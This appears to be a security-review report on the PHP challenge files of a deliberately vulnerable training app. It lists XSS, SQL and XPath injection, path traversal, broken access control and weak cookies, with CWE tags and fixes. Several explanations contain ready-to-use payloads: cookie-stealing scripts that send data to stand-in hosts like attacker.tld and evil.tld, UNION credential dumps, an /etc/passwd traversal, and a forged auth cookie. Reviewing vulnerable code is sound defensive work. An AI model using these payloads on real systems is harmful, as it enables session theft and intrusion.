
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) via unescaped `$_POST['user']` and `$_POST['resource']`
- **File**: `challenges/single/AccessControlMatrix/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```
            if (isset($_POST['user'])) {
                $userId = $this->getUserId($_POST['user']);
                $resource = $_POST['resource'];
                $userRole = \jf::$RBAC->Users->AllRoles($userId);
                $userRoleTitle = $userRole[0]['Title'];

                $string = "<h4>User $_POST[user] [".
                    $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: Both `$_POST['user']` and `$_POST['resource']` are concatenated directly into an HTML fragment (`$string`) which is then appended to `$this->htmlContent` and rendered to the browser (line 87) with no encoding (`htmlspecialchars`) and no output filtering. An attacker can submit a request such as `user=<img src=x onerror=...>` or `resource="></h4><script>/*...*/</script>` and have arbitrary JavaScript execute in the victim's session context. Because the payload travels in a POST body, it can be triggered from a cross-origin auto-submitting form on an attacker-controlled page (XSS/CSRF hybrid), yielding session cookie theft, state-changing requests against the WebGoat app (e.g., marking the lesson completed, invoking other lesson actions), and full DOM takeover of the victim's session.

### [LOW] Unvalidated/uninitialized `$_POST['resource']` used in authorization decision
- **File**: `challenges/single/AccessControlMatrix/index.php:69`
- **CWE**: CWE-20
- **Evidence**:
```
            $resource = $_POST['resource'];
```
- **Explanation**: The `resource` parameter is read and immediately passed to the authorization check `\jf::Check($resource, $userId)` without existence or allow-list validation, while `user` is checked with `isset()`. An attacker (or a scripted client) can omit the parameter or send arbitrary resource identifiers; the missing key produces an error/`null` value that flows into the permission evaluation and the response, and any resource string not present in the RBAC matrix is still processed by the check. This weakens the "deny by default" contract of the access-control matrix and gives an attacker control over the identifier that drives the authorization outcome (it is also the second injection point in the XSS above).

## challenges/single/BusinessLayerAccessControl/index.php

## Security Review — `challenges/single/BusinessLayerAccessControl/index.php`

### [CRITICAL] Missing server-side authorization on destructive “Delete” action (broken access control)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91`
- **CWE**: CWE-862
- **Evidence**:
```php
            } elseif ($_POST['action'] == "Delete") {
                $loggedUser = $this->getSessionData(self::SESSION_NAME);

                if ($_POST['user'] == $loggedUser) {
                    //User trying to delete itself. Error!!
                    $this->addErrorMessage("Cannot delete itself");
                } else {

                    $loggedInUserRole = $this->getRole($loggedUser);
                    if ($loggedInUserRole == "employee") {
                        $this->setCompleted(true);
                    }

                    $this->deleteUser($_POST['user']);
                }
```
- **Explanation**: The “Delete” button is only *rendered* for the `admin` role (line 191‑197), but the handler never verifies the caller's role, session validity, or even that a session exists before executing `DELETE FROM … WHERE id = ?`. Any unauthenticated visitor (or a low‑privilege `employee`) can simply POST `action=Delete&user=<id>` and permanently destroy arbitrary account rows. When no session exists, `$loggedUser` is `null`, `getRole(null)` yields no role, and the code falls straight through to `deleteUser()` — the role lookup at line 99 is used only to flip a lesson flag, not to authorize. This is a complete authentication + authorization bypass on a destructive operation (CWE‑862/CWE‑285).

### [CRITICAL] Unauthenticated / IDOR disclosure of all user PII and credit-card data via “View”
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87`
- **CWE**: CWE-639
- **Evidence**:
```php
            } elseif ($_POST['action'] == "View") {
                $this->showScreen3();
                return true;
```
```php
    private function showScreen3()
    {

        $userDetails = $this->getUsers($_POST['user']);
```
- **Explanation**: The record returned is chosen entirely from the user-supplied `$_POST['user']` key, with no ownership check against the session identity and no requirement that the user be logged in at all (the branch executes before the `if ($userId = $this->getSessionData(...))` gate at line 109). An attacker — authenticated as any `employee`, or completely anonymous — enumerates `user=1…7` and receives full home address, phone, salary, credit-card number and limit for every account, including `admin` and `manager` rows. This is a direct broken-object-level-authorization / insecure direct object reference flaw leaking sensitive personal and payment data.

### [HIGH] Passwords stored and compared in cleartext
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265`
- **CWE**: CWE-256
- **Evidence**:
```php
        $userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
        return (count($userResult) > 0 ? 1: 0);
```
- **Explanation**: The `password` column is declared `varchar(50)` (line 301) and populated with raw values (`'larry'`, `'john'`, …, lines 308‑321). Authentication performs a direct equality match on the plaintext secret, meaning no salted hash (bcrypt/argon2/PBKDF2) is used. Any read access to the database — via a backup file, a leaked dump, SQL injection elsewhere, or an insider — instantly yields every account credential, and users who reuse these passwords are compromised on other systems.

### [HIGH] Hard-coded credentials including an administrative account
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:305`
- **CWE**: CWE-798
- **Evidence**:
```php
            ('manager', 'David', 'Giambi', 'david', '5132 DIMM Avenue',
            'New York, NY', '610-521-8413', '100000', '6981754825018101', '10000'),
            ('admin', 'John', 'Wayne', 'john', '129 Third St',
            'New York, NY', '610-213-1134', '200000', '4437334565679921', '30000')"
```
- **Explanation**: Every valid username, password and role is committed in source control. Anyone with repository (or compiled-bundle) read access knows the `admin` credential (`john`) outright, giving full privilege over the application without needing to brute force or phish. The login screen additionally leaks the full user list *and* their roles to unauthenticated visitors (line 129: `($user[role])`), handing an attacker a ready-made map of high-value accounts.

### [MEDIUM] Cleartext storage and unmasked rendering of full credit-card numbers
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:236`
- **CWE**: CWE-312
- **Evidence**:
```php
                        <th>Credit Card</th>
                        <td>$userDetails[cc_no]</td>
```
- **Explanation**: Primary Account Numbers are persisted unencrypted in the `cc_no varchar(20)` column (lines 302, 309‑321) and printed in full to the browser by `showScreen3()`. Combined with the IDOR above, complete PANs plus card limits are obtainable for every user by anyone; this violates PCI‑DSS requirements (Req. 3 – render only the BIN/last four digits, encrypt PAN at rest) and turns any data exposure into a full payment-fraud vector.

### [MEDIUM] No CSRF protection on state-changing POST actions
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:157`
- **CWE**: CWE-352
- **Evidence**:
```php
        $this->htmlContent .= '<div class="row">
            <div class="col-md-4 col-md-offset-1">
                <form class="form-horizontal" method="POST">
```
- **Explanation**: The forms that trigger `Delete`, `View` and `Logout` are plain `method="POST"` submissions with no anti-CSRF token, and the dispatcher at line 83 acts purely on the presence of `$_POST['action']`. An attacker page can auto-submit `action=Delete&user=<id>` (or `action=View`) from a victim's browser while the victim's session cookie is still valid, causing unauthorized account deletion or forcing the victim's browser to fetch and transmit other users' PII/credit-card records.

## challenges/single/FailOpenAuthentication/index.php

### [CRITICAL] Fail-Open Authentication Bypass (session written before credential check)
- **File**: `challenges/single/FailOpenAuthentication/index.php:76`
- **CWE**: CWE-287
- **Evidence**:
```php
                $this->saveSessionData(self::SESSION_NAME, $_POST['username']);

                try {
                    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
                        // Login successful using valid credentials
                        // Do nothing
                    } else {
                        // Login not successful. Delete the session, show the message
                        $this->deleteSessionData(self::SESSION_NAME);
                        $this->addErrorMessage("Invalid username or password");
                    }
                } catch (\Exception $e) {
                    // Because of the exception session
                    // is not deleted and Login in successful
                    $this->setCompleted(true);
                }
```
- **Explanation**: The authenticated session (`login` = attacker-supplied `username`) is created **before** the credentials are verified. The only place the session is torn down on failure is the `else` branch, so any exception raised while evaluating the condition skips cleanup and leaves the attacker logged in. An attacker simply omits `password` (or sends it in a type that provokes a warning/`TypeError` under a strict error handler), catches nothing in the failure path, and gains an authenticated session with an arbitrary username — full authentication bypass. Even with valid-looking input, the ordering means the "secure" path is decided by whether an exception happens to be thrown rather than by a positive authentication check (fail-open instead of fail-closed).

### [HIGH] Reflected/Stored XSS in Welcome Message
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```php
        $this->removeHTMLForm();
        $this->htmlContent .= "<h4>Welcome $username.</h4><br>
        <form method='POST'><input type='submit' name='logout' value='Logout' class='btn btn-default'></form>";
```
- **Explanation**: `$username` originates from `$_POST['username']` (line 76 `saveSessionData`) and is concatenated into the HTML response without any encoding or sanitization. A payload such as `webgoat<script>...</script>` (or `</h4><img src=x onerror=alert(1)>`) is executed in the victim's browser. Because the value is persisted in the server-side session and re-rendered on every subsequent request (line 99-102), the injected script runs on each page load, enabling session/cookie theft, CSRF-style state-changing actions, and defacement.

### [MEDIUM] Hardcoded Credentials in Source
- **File**: `challenges/single/FailOpenAuthentication/index.php:31`
- **CWE**: CWE-798
- **Evidence**:
```php
    const USERNAME = "webgoat";
    const PASSWORD = "webgoat";
```
- **Explanation**: The authentication secret is compiled directly into the source file. Anyone with read access to the repository, a backup, or a disclosed `.php` file/PHAR artifact learns valid credentials and can log in directly, bypassing the intended lesson logic entirely. Secrets must be loaded from configuration/secret storage outside the codebase.

## challenges/single/ForcedBrowsing/index.php

_No vulnerabilities found._

## challenges/single/ForgotPassword/index.php

### [HIGH] Reflected Cross-Site Scripting via `$_POST['username']`
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```
                //Show the password
                $message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
                $this->htmlContent .= $message;
```
- **Explanation**: The raw superglobal `$_POST['username']` is concatenated directly into an HTML string that is appended to `$this->htmlContent` and later rendered by the lesson template, with no `htmlspecialchars()`/output encoding whatsoever. Any value that survives the guard on line 73 (which uses loose `==` comparison, so it is also satisfied by array/non-canonical inputs such as `username[]=...`) is written verbatim into the response body and can carry `<script>`, event-handler or attribute-breaking payloads that execute in the victim's session — enabling cookie/session theft, CSRF-token harvesting and forced actions against the WebGoat/PHP application origin. Because the same response also discloses the account password, an attacker who injects script here can silently exfiltrate the recovered credential. The handler additionally performs no CSRF token validation (line 71), so the POST that triggers the response can be induced from a cross-origin page.

### [MEDIUM] Hardcoded Credential (admin password) Embedded in Source
- **File**: `challenges/single/ForgotPassword/index.php:34`
- **CWE**: CWE-798
- **Evidence**:
```
    const USERNAME = "admin";
    const FAV_COLOR = "green";
    const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The `admin` account's password and the secret "favourite colour" answer are committed as class constants in plain source. Anyone with read access to the repository, to a built artifact, or to a leaked backup/`.inc` file obtains long-lived, non-rotatable credentials that are never invalidated by a password change, and the same value is then rendered straight into the HTTP response (line 81). This is also the authentication factor for the whole flow: the "recovery" is decided purely by a guessable, statically stored answer, with no rate limiting or lock-out (see the hint on line 62), so the secret can be brute-forced remotely as well as read from source.

## challenges/single/HTTPOnly/index.php

### [MEDIUM] Session cookie issued without the HttpOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **Evidence**:
```
        setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The lesson unconditionally issues a session-style cookie (`unique2u`) with the seventh `setcookie()` parameter (`httponly`) explicitly set to `false`. Because the flag is absent, any JavaScript executing in the page (e.g. through an XSS payload injected elsewhere on the app, or a malicious third-party script on a shared host) can read the value with `document.cookie` and exfiltrate it to an attacker-controlled endpoint, hijacking the user's session. The same weak cookie is re-issued on line 76 whenever the form is submitted, so the attacker-controlled state persists across requests.

### [MEDIUM] Hard-coded, predictable session identifier
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **Evidence**:
```
        setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The "session" value is a constant literal string that is identical for every visitor and is visible in the public source of the challenge. An attacker does not even need to steal it — they can simply send `Cookie: unique2u=SESSION-123456678` to impersonate any user. Because the value is also not generated with a CSPRNG and never rotated on privilege/state change, it provides no authentication strength at all (CWE-330 / CWE-798 style weakness).

### [LOW] Cookie sent without Secure and SameSite attributes
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **Evidence**:
```
        setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The `secure` and `samesite` parameters are omitted, so PHP falls back to `session.cookie_secure=0` / no `SameSite` attribute. The cookie is therefore transmitted over cleartext HTTP (readable by any network-positioned attacker via sniffing or HTTP downgrade / sslstrip-style MITM) and is attached to cross-site requests, which enables CSRF-style replay of the cookie and broadens the exposure window for the non-HttpOnly flag described above.

## challenges/single/HiddenFields/index.php

### [HIGH] Client-controlled price used for billing and completion decision (reliance on untrusted input)
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-807 (also CWE-639 / CWE-352-adjacent trust-boundary failure)
- **Evidence**:
```php
        if (isset($_POST['submit'])) {

            $amountCharged = $_POST['quantity'] * $_POST['price'];
            $this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

            if ($_POST['price'] < 3000) {
                $this->setCompleted(true);
            }
        }
```
- **Explanation**: The unit price is taken straight from the HTTP request (the hidden form field) instead of being looked up server-side from a product catalog, and it is then used both to compute the amount "charged" and to decide whether the lesson is marked complete. An attacker only needs to intercept the POST and modify `price` (e.g. `price=0.01`) to charge themselves an arbitrary amount — in a real e-commerce flow this is direct financial loss via parameter tampering. Because the very same untrusted value gates `setCompleted(true)`, the security/business decision (`price < 3000`) is enforced entirely on the client side, so the completion state can be forged by anyone who can craft the request, regardless of what the UI displays. There is no server-side validation, no signed/HMAC-protected token over the hidden field, and no session-stored order data to compare against, so tampering is undetectable.

  Remediation: never trust price/amount values from the client — resolve the price from the database using the item identifier, validate that `quantity` is a positive integer, and derive any authorization/completion decision from server-side state (or a signed, integrity-protected token) rather than from request parameters.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected Cross-Site Scripting via unescaped `username` POST parameter
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
            $userName = urldecode($_POST['username']);

            if (strpos($userName, "\n") !== false) {   // If the submission is correct
                $this->setCompleted(true);
                $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
            }
            $this->htmlContent .= " $userName";
```
- **Explanation**: The value of `$_POST['username']` is taken from the request, explicitly decoded with `urldecode()` (so an attacker can smuggle encoded payloads and even double-encode them to slip past naive filtering), and then concatenated straight into `$this->htmlContent`, which is later emitted as raw HTML in the response. No HTML entity encoding (`htmlspecialchars()` / `filter_var(...)`) or context-aware escaping is applied, and the only transformation performed is replacing `\n` with `<br>`, which does nothing to stop markup or script constructs. An attacker can submit (or auto-submit from a hostile page, since the parameter is not tied to any anti-CSRF/GET-restricted flow) a username such as:

```
Smith%0d%0a<script>document.location='https://attacker.tld/?c='+document.cookie</script>
```

Because the decoded payload contains `<script>` tags, the victim's browser executes it in the WebGoat application origin. This yields full session/cookie theft, credential/form hijacking, and arbitrary actions performed as the logged-in user within the app (the attacker-controlled script can also silently drive the form to mark the lesson completed, showing that the server-side "correct submission" check at line 69 is trivially forgeable by the same input). The same injection point allows DOM defacement, phishing overlays and drive-by payloads.

Fix: encode all output, e.g. `$this->htmlContent .= " " . htmlspecialchars($userName, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');` and drop the manual `urldecode()` of already-decoded superglobal data.

## challenges/single/NumericSQLInjection/index.php

### [CRITICAL] SQL Injection via unsanitized `station` POST parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **Evidence**:
```
    private function getWeatherInfo($id = null)
    {

        if ($id == null) {
            return \jf::SQL("SELECT * FROM ".self::TABLE_NAME);
        } else {
            return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
        }
    }
```
- **Explanation**: `$_POST['station']` is passed straight from the request (line 106: `$queryResults = $this->getWeatherInfo($_POST['station']);`) into `getWeatherInfo()` and concatenated verbatim into the SQL statement. Because the value is not quoted, no casting to int, and no parameter binding, an attacker supplies arbitrary SQL, e.g. `station=101 OR 1=1` to dump the whole table, `station=0 UNION SELECT user,password,3,4,5 FROM jf_users` to exfiltrate credentials/other tables, or stacked/boolean/blind techniques to enumerate the schema. This leads to full read (and, depending on DB account privileges, write/modify) access to the application database and potential authentication bypass of the lesson-completion check at line 121-124.

### [HIGH] Reflected Cross-Site Scripting via `$_POST['station']` echoed into HTML
- **File**: `challenges/single/NumericSQLInjection/index.php:88`
- **Evidence**:
```
            $this->htmlContent .= "<div class='alert alert-warning'>
                SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw `$_POST['station']` value is concatenated into the generated HTML with no `htmlspecialchars()`/encoding. Any visitor who is tricked into submitting a form whose `station` field contains a payload such as `<img src=x onerror=alert(document.cookie)>` (or `<script>…</script>`) gets that payload executed in their browser context. This enables session/cookie theft, CSRF-style state-changing requests as the victim, and full DOM tampering of the page.

### [MEDIUM] Unescaped database values rendered into HTML (stored/second-order XSS sink)
- **File**: `challenges/single/NumericSQLInjection/index.php:109`
- **Evidence**:
```
              foreach ($queryResults as $result) {
                  $this->htmlContent .= "
                  <tr>
                      <td>$result[station]</td>
                      <td>$result[name]</td>
                      <td>$result[state]</td>
                      <td>$result[min_temp]</td>
                      <td>$result[max_temp]</td>
                  </tr>";
              }
```
- **Explanation**: Every column returned by the (injectable) query is interpolated into the table markup without output encoding. Because the same endpoint accepts attacker-controlled SQL through the `UNION`/concatenation flaw above, an attacker can make the query return rows whose `name`/`state` columns contain script (`UNION SELECT 1,'<script>…</script>',…`), which is then rendered and executed in the victim's browser — a second-order XSS path that is not covered by the direct `$_POST` reflection alone.

## challenges/single/PathBasedAccessControl/index.php

### [CRITICAL] Path Traversal / Arbitrary File Read via Unsanitized `file` POST Parameter
- **File**: `challenges/single/PathBasedAccessControl/index.php:86`
- **CWE**: CWE-22
- **Evidence**:
```php
        if (isset($_POST['file'])) {

            $fileName = $_POST['file'];
            $filePath = $allowedDir.$fileName;

            if (file_exists($filePath)) {
                // Add pre tags so that file is displayed in actual format
                $this->htmlContent .= "$fileName<pre>";
                $this->htmlContent .= file_get_contents($filePath);
                $this->htmlContent .= "</pre>";
```
- **Explanation**: The `file` POST parameter is concatenated directly onto `$allowedDir` with no canonicalization, no `basename()` filtering and no check that the result stays inside the intended directory. An attacker simply posts `file=../../../../etc/passwd` (or `....//`, URL-encoded variants, or an absolute-path-escaping trick such as `file=../../WebGoat/WebGoat-8.0/maven/target/...`), and `file_get_contents()` returns the contents of any file the web-server user can read — `/etc/passwd`, SSH keys, application configuration with DB credentials, source code, etc. Because the contents are rendered back into the HTTP response, this is a fully readable arbitrary-file-disclosure primitive (and can be turned into RCE-level impact when combined with source/config disclosure). The same weakness is trivially reachable even without tampering, since the value is fully attacker-controlled rather than restricted to the listed directory.

### [HIGH] Reflected Cross-Site Scripting via Unescaped User Input in Response
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
                $this->htmlContent .= "$fileName<pre>";
                $this->htmlContent .= file_get_contents($filePath);
                $this->htmlContent .= "</pre>";
```
- **Explanation**: `$fileName` (raw `$_POST['file']`) is written straight into the HTML response with no `htmlspecialchars()`/encoding. A victim who is lured into submitting a form (or an attacker who auto-submits a cross-origin form / uses a same-origin request) with `file=<existing file>` and a payload injected into the traversal segment, e.g. `file=content.html><img src=x onerror=alert(document.cookie)>`, will have the payload executed in the victim's browser context. Additionally, line 92 echoes arbitrary file contents unescaped, so any file whose content contains HTML/JS (e.g. an uploaded or attacker-influenced file in the `files/` directory) is rendered as live markup — stored XSS as well. Impact: session/CSRF-token theft, same-origin actions performed as the logged-in user, and page defacement.

## challenges/single/SessionFixation/index.php

### [HIGH] Stored XSS via unescaped user-supplied email content
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```
        if (isset($_POST['stage1'])) {  // Stage 1 submission
            $validLink = "?SID=";
            if (strpos($_POST['content'], $validLink)) {
                // If SID is present in the URL
                $this->saveSessionData(self::SESSION_LEVEL, 2);  // Stage 2
                $this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
            } else {
                $this->addErrorMessage("Please try again!");
            }
```
```
        $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
        $this->htmlContent .= $emailContent;
```
- **Explanation**: `$_POST['content']` is stored in the session after only a `strpos()` substring check (which any payload containing `?SID=` trivially satisfies) and is later concatenated verbatim into the HTML response with no `htmlspecialchars()`/encoding. An attacker can host a page that silently auto-submits a POST to this endpoint (`stage1` + `content=<script>…</script>…?SID=x`), which also flips the victim's lesson level to 2 server-side. When the victim next opens the lesson, the attacker's HTML/JavaScript executes in their session (session/CSRF-token theft, forced actions, defacement). The same handler is reachable without any authentication or anti-CSRF token.

### [HIGH] Reflected XSS / HTML attribute injection via HTTP_HOST in replaceURLInContent()
- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-79
- **Evidence**:
```
        $anchor = "<a href='?'";
        $anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";

        $this->htmlContent = str_replace($anchor, $anchorWithURL, $this->htmlContent);
```
- **Explanation**: The raw `Host` header and request URI are interpolated into an HTML attribute with no quoting/encoding. A request with a crafted `Host` value such as `x' onmouseover='alert(document.cookie)` (or `x'onload=...` inside an injected element) breaks out of the `href` attribute and injects arbitrary attributes/markup that are rendered on the Stage 1 page. Host-header poisoning (cache poisoning, password-reset/link poisoning) and reflected XSS are both possible, since the value is trusted while the `Host` header is fully attacker controlled in many proxy/HTTP-request scenarios.

### [MEDIUM] Hardcoded application credentials
- **File**: `challenges/single/SessionFixation/index.php:34`
- **CWE**: CWE-798
- **Evidence**:
```
    const USERNAME = "Jane";
    const PASSWORD = "tarzan";
```
- **Explanation**: The authentication material is compiled into the source and is additionally published in the client-visible hint list (`'Stage 3: Log in as Jane with user name jane and password tarzan'`, line 67). Anyone with repository read access — or any user reading the rendered hints — knows valid credentials. If these constants are reused elsewhere or the pattern is copied into real code, the credential is impossible to rotate without a code deployment, and the plaintext password can be recovered from source/control-flow leaks.

### [MEDIUM] Sensitive state carried in URLs and accepted from the client
- **File**: `challenges/single/SessionFixation/index.php:86`
- **CWE**: CWE-598
- **Evidence**:
```
        } elseif ($this->getSessionData(self::SESSION_LEVEL) == 2 && isset($_GET['SID'])) {
            // Correct submission of Stage 2
            $this->saveSessionData(self::SESSION_LEVEL, 3);
            $this->saveSessionData(self::SESSION_STAGE2, $_GET['SID']);
        } elseif ($this->getSessionData(self::SESSION_LEVEL) == 3 && isset($_POST['stage3'])) {
            // Submission of Stage 3
            if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
                // Valid Login
                $this->saveSessionData(self::SESSION_LEVEL, 4);
```
- **Explanation**: The server trusts a client-supplied `SID` value taken from the query string and treats a bare `GET` request (`?SID=...`, lines 83 and 95) as a state-advancing event, including the transition that follows a successful "login" without any call to regenerate the session identifier. Consequences: the session identifier/value is leaked through `Referer` headers, browser history, proxy and web-server access logs; and an attacker who can trick a logged-in user into loading a URL (`<img src="...?SID=...">`) can drive server-side state transitions (CSRF on state-changing GET). The same pattern in real code is the classic session-fixation/authentication-state-skew defect this lesson is named after.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Authentication bypass via trivially forgeable / reversible “AuthCookie”
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:89`
- **CWE**: CWE-330
- **Evidence**:
```php
        // If cookie already exists, verify it
        if (isset($_COOKIE[self::AUTH_COOKIE])) {

            if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME1.self::SALT)) {
                $this->showWelcomeMessage(self::USERNAME1);
            } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME2.self::SALT)) {
                $this->showWelcomeMessage(self::USERNAME2);
            } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME3.self::SALT)) {
                // If the cookie is correctly guessed
                $this->showWelcomeMessage(self::USERNAME3);
                $this->setCompleted(true);
            }
        }
```
```php
    private function encode($string)
    {
        for ($i = 0; $i < strlen($string); $i++) {
            $string[$i] = chr(ord($string[$i]) + 1);
        }

        return strrev($string);
    }
```
- **Explanation**: Server‑side authorization is based solely on a client‑supplied cookie whose value is produced by `encode()` — a deterministic, key‑less transformation (shift every byte by +1, then reverse the string) combined with the hardcoded salt `"12345"`. There is no signature, MAC, randomness, server‑side session record, or expiry, so the token is fully predictable and reversible. Anyone who reads the source (or simply observes one legitimate cookie) can mint a token for **any** username without knowing a password: e.g. `encode("alice" . "12345")` = `strrev("bmjdf" . "23456")` = `65432fdjmb`, so sending `Cookie: AuthCookie=65432fdjmb` makes the server render the authenticated “welcome” view for `alice` and mark the lesson completed. The same technique forges `webgoat` (`65432ubphcfx`) and `owasp`. Because the cookie is never validated against a server-side store, an attacker can also craft it offline, brute force it, or replay it indefinitely (it has no expiration and logout only clears the local copy). This is a complete authentication/authorization bypass.

### [MEDIUM] Authentication cookie set without Secure / HttpOnly / SameSite flags
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72`
- **CWE**: CWE-1004
- **Evidence**:
```php
                setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
                $this->showWelcomeMessage($_POST['username']);
            } elseif ($_POST['username'] == self::USERNAME2 && $_POST['password'] == self::USERNAME2) {
                setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME2.self::SALT));
```
- **Explanation**: The cookie that the application treats as proof of identity is emitted with `setcookie($name, $value)` only — no `secure`, `httponly`, `samesite`, or `path` options. Consequences: (1) the auth token is transmitted in clear text over any HTTP request, so a network/MITM position yields a full account takeover (and, given the reversible encoding above, the token is also trivially forgeable); (2) it is readable by JavaScript (`document.cookie`), so any XSS or injected third‑party script can exfiltrate the credential; (3) with no `SameSite` attribute the cookie is attached to cross‑site requests, enabling CSRF against the login/session‑bearing endpoints. The same defect exists for the logout call at line 84.

### [LOW] Hardcoded credentials and secret salt; password equals username
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:31`
- **CWE**: CWE-798
- **Evidence**:
```php
    const AUTH_COOKIE = "AuthCookie";
    const USERNAME1 = "webgoat";
    const USERNAME2 = "owasp";
    const USERNAME3 = "alice";
    const SALT = "12345";
```
- **Explanation**: All valid accounts and their passwords are compiled into the source, and the authentication scheme enforces `password == username` (line 71/74 compare `$_POST['password']` against the same `USERNAME*` constant). Anyone with read access to the code (or the shipped archive/repo) immediately knows the credentials, and the “secret” `SALT` used to build the auth token is a five‑character constant, which collapses the token space and makes the cookie brute‑forceable/forgeable offline. Because the accounts are static, no credential rotation or revocation is possible, and compromised tokens stay valid forever.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in login query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-89
- **Evidence**:
```php
            try {
                $employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: The `username` and `pass` POST parameters are interpolated directly into the XPath expression string passed to `SimpleXMLElement::xpath()`, with no escaping, quoting, or parameterization. An attacker can break out of the string literal and inject arbitrary XPath logic, e.g. submitting `username = ' or 1=1 or loginID='` and any value for `pass`, which yields the predicate `loginID='' or 1=1 or loginID='' and passwd=''` and returns every `<employee>` node — a complete authentication bypass. Because the result set is then echoed back into the response table (login ID, account number, salary), this is also a data-extraction primitive: blind/boolean-based expressions such as `' or contains(name,'S') or loginID='` let an attacker enumerate any element of the XML document character by character, and node functions can be used to walk the whole document tree. Additionally, the success check `count($employees) > 1` (line 76-79) means the injected multi-node response simultaneously marks the lesson as completed, so the same injection defeats the authorization state check. Fix by using an XPath expression with bound/escaped literals (or DOMXPath with `//employee[loginID=$u]`-style lookups via `evaluate()`/prepared values), validating input against an expected character set, and requiring exactly one matching record.

## challenges/single/XSS1/index.php

### [HIGH] Reflected Cross-Site Scripting via unsanitized `pin` POST parameter
- **File**: `challenges/single/XSS1/index.php:71`
- **CWE**: CWE-79
- **Evidence**:
```
            $pin = $_POST['pin'];

            if (!is_numeric($pin) || (strlen($pin) != 3)) {
                $message = "Sorry, the pin '$pin' is Invalid";
                $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The raw value of `$_POST['pin']` is concatenated into an HTML string with no output encoding (`htmlspecialchars`/`ENT_QUOTES`) or context-aware escaping, and then rendered as part of `$this->htmlContent`. The `is_numeric()`/`strlen()` check only selects the *branch*; it does not sanitize the value — in fact any non-numeric payload (e.g. `<script>document.location='//evil.tld/?c='+document.cookie</script>`) is exactly what takes the vulnerable branch and gets reflected. Because the response is produced from a POST body, an attacker can force a victim to a page containing an auto-submitting form (or trick the victim via CSRF-style auto-POST) to execute script in the victim's WebGoat session. Impact: theft of the `JSESSIONID` cookie / session hijacking, scraping of the on-page credit-card form fields, and actions performed as the logged-in user (including the "complete lesson" state).

### [MEDIUM] Lesson completion can be forced by the client (`success` POST parameter)
- **File**: `challenges/single/XSS1/index.php:79`
- **CWE**: CWE-639 / CWE-807 (client-controlled trust of an authorization/state decision)
- **Evidence**:
```
        // If the submission is correct
        if (isset($_POST['success'])) {
            $this->setCompleted(true);
        }
```
- **Explanation**: Completion state is decided solely from the presence of a request parameter. The server never verifies that the server-side check on line 70 actually succeeded (no session/flag is set on the successful branch and re-validated here). Anyone can send `POST success=1` (plus any form data) and mark the lesson completed, bypassing the intended exercise solution. This is a broken-access-control / server-trust flaw in the state transition; the fix is to set a server-side completion flag inside the `else` branch on line 73 instead of trusting a request parameter.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS) via unsanitized message output
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```
        if (isset($_POST['submit'])) {
            $this->addMessage($_POST['message']);
        }
...
        $allMessages = $this->getMessages();
        if ($allMessages) {     //If there are some messages
            foreach ($allMessages as $message) {
                $this->htmlContent .= "<li>$message[message]</li>";
            }
        }
```
